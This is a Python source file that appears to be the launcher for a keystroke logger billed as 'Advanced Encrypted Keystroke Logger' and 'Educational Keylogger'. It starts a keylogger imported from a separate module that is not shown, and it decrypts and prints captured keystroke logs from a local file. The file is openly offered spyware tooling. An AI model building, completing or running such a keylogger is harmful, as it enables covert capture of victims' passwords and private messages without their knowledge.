import argparse
import sys
import os
from colorama import init, Fore
from logger_core import Keylogger
from encryption_manager import EncryptionManager

init(autoreset=True)

def banner():
    print(Fore.RED + r"""
   ______ _       __                  _____ __             __        
  / ____/(_)___  / /_  ___  _____   / ___// /__________  / /_____  
 / /   / / __ \/ __ \/ _ \/ ___/   \__ \/ __/ ___/ __ \/ //_/ _ \ 
/ /___/ / /_/ / / / /  __/ /      ___/ / /_/ /  / /_/ / ,< /  __/ 
\____/_/ .___/_/ /_/\___/_/      /____/\__/_/   \____/_/|_|\___/  
      /_/                                                         
    """ + Fore.WHITE + "      >> Advanced Encrypted Keystroke Logger <<\n")

def decrypt_logs(log_file="encrypted_logs.txt"):
    if not os.path.exists(log_file):
        print(Fore.RED + f"[!] Log file '{log_file}' not found.")
        return

    manager = EncryptionManager()
    print(Fore.CYAN + f"[*] Decrypting {log_file}...\n")
    
    with open(log_file, "rb") as f:
        lines = f.readlines()
        
    for line in lines:
        line = line.strip()
        if not line: continue
        decrypted = manager.decrypt_data(line)
        print(Fore.GREEN + decrypted)
        print(Fore.WHITE + "-" * 50)

def main():
    banner()
    parser = argparse.ArgumentParser(description="Educational Keylogger")
    parser.add_argument("--start", action="store_true", help="Start the keylogger")
    parser.add_argument("--decrypt", action="store_true", help="Decrypt and read logs")
    parser.add_argument("--interval", type=int, default=10, help="Log flush interval in seconds")
    
    args = parser.parse_args()

    if args.start:
        print(Fore.YELLOW + f"[*] Initializing Keylogger (Interval: {args.interval}s)")
        logger = Keylogger(interval=args.interval)
        try:
            logger.start()
        except KeyboardInterrupt:
            print(Fore.RED + "\n[!] Stopping Keylogger...")
            logger.stop()
            sys.exit()

    elif args.decrypt:
        decrypt_logs()

    else:
        parser.print_help()

if __name__ == "__main__":
    main()
